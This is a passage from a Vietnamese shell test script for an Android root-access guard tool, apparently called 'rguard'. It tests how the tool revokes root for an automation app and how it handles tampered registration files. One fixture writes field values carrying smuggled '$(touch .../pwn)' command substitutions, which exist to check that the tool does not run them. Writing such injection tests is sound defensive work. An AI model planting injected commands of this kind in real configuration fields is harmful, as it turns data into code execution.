  : > "$D/chuky"; ck "tự động hoá: Android chưa trả lời thì không kết luận là giả" 'au "au_state; echo \$AU_ST" | grep -qx unk'; echo a1b2c3 > "$D/chuky"
  # thu hồi lúc máy đang khoá: giết app và shell root nó đẻ ra, chừa tiến trình khác
  python3 -c 'import os,time
c=os.fork()
if c==0: time.sleep(60); os._exit(0)
os.setuid(10777); time.sleep(60)' & pa=$!; sleep 60 & pb=$!; pc=; for x in $(seq 50); do pc=$(pgrep -P $pa) && [ "$(stat -c %u /proc/$pa)" = 10777 ] && break; sleep 0.1; done; rm -f "$D/pm"
  ck "tự động hoá: thu hồi không cần bảo trì" '[ "$(au "cmd_auto off" | tail -n 1)" = OK ] && grep -qx "pm disable-user --user 0 vn.auto" "$D/pm" && [ -n "$pc" ] && ! grep -q "^State:.[RSDTt]" /proc/$pc/status 2>/dev/null'
  ck "tự động hoá: thu hồi không đụng tiến trình khác" 'kill -0 $pb'; kill $pb; wait $pa $pb 2>/dev/null
  ck "tự động hoá: thu hồi rồi thì báo động lại, nhắc tắt root" '[ "$(au "echo vn.auto | su_la")" = vn.auto ] && au "WARN=0; HIGH=0; kd=\$(kpm_dump); add() { echo \"\$1\"; }; au_check" | grep -q "vẫn còn cấp root"'
  echo "$MO" > "$D/kd"; ck "tự động hoá: đăng ký lại thì bật app lại" '[ "$(au "cmd_auto add vn.auto" | tail -n 1)" = OK ] && grep -qx "pm enable --user 0 vn.auto" "$D/pm" && [ ! -e "$D/auto_off" ]'
  sed -i 's/^app=.*/app=com.android.settings/' "$D/baseline/auto_app"; rm -f "$D/pm"
  ck "tự động hoá: tệp đăng ký bị sửa thành app hệ thống thì thu hồi không tắt gì" '[[ "$(au "cmd_auto off" | tail -n 1)" == "LOI Tệp đăng ký"* ]] && [ ! -e "$D/pm" ]'
  printf 'app=vn.auto\nuid=x[$(touch %s/pwn)]\nsig=a1b2c3\noff=$(touch %s/pwn)\n' "$W" "$W" > "$D/baseline/auto_app"
  ck "tự động hoá: tệp đăng ký bị nhét lệnh thì bỏ qua, không chạy" 'au "au_check; cmd_auto; cmd_auto off" >/dev/null; [ ! -e "$W/pwn" ]'
  # cùng việc đó trên SukiSU Nova: danh sách root là tệp nhị phân của ksud, app quản lý là com.sukisu.nova
  rm -rf "$D/baseline" "$D/auto_off" "${W:?}/adb/ap"; mkdir -p "$D/baseline" "$W/adb/ksu"; echo 'com.sukisu.nova 10321 0 /x' >> "$W/pl"
  python3 - "$W/adb/ksu/.allowlist" <<'P'
import struct,sys
r=lambda k,u: struct.pack('<I',3)+k.ljust(256,b'\0')+struct.pack('<iB',u,1)
open(sys.argv[1],'wb').write(struct.pack('<II',0x7f4b5355,3)+r(b'vn.auto',10777).ljust(776,b'\0'))
P
  au() { RT=ksu lib "$AU$1"; }
  ck "SukiSU Nova, tự động hoá: không nhận app quản lý" '[[ "$(au "cmd_auto add com.sukisu.nova")" == *LOI*"quản lý"* ]]'
  ck "SukiSU Nova, tự động hoá: đăng ký được, thấy app đã có root" 'o=$(au "cmd_auto add vn.auto"); [ "$(tail -n 1 <<<"$o")" = OK ] && [[ "$o" != *"chưa có root"* ]]'
  echo "$KH" > "$D/kd"; ck "SukiSU Nova, tự động hoá: im đúng app, thu hồi nhắc tắt root trong SukiSU" '[ -z "$(au "echo vn.auto | su_la")" ] && o=$(au "cmd_auto off") && [ "$(tail -n 1 <<<"$o")" = OK ] && [[ "$o" == *"SukiSU > Siêu người dùng"* && "$o" != *APatch* ]]'
  rm -rf "$D"/{chuky,kd,pm,note,auto_off,baseline} "${W:?}/adb/ksu"; mkdir -p "$D/baseline"

  ck "lệnh lạ: báo và trả mã lỗi" '! rg khongco 2>/dev/null && rg khongco 2>&1 | grep -q "Không có lệnh"'
  ck "bài thử lạ: không chạy bài mô phỏng" '! rg test khongco >/dev/null && rg test khongco | grep -q "Không có bài thử"'
  ck "rguard log chữ: báo cách dùng" 'rg log abc | grep -q "Dùng:"'
done
if [ $bad = 0 ]; then echo "ĐẠT HẾT"; else echo "CÓ LỖI"; exit 1; fi
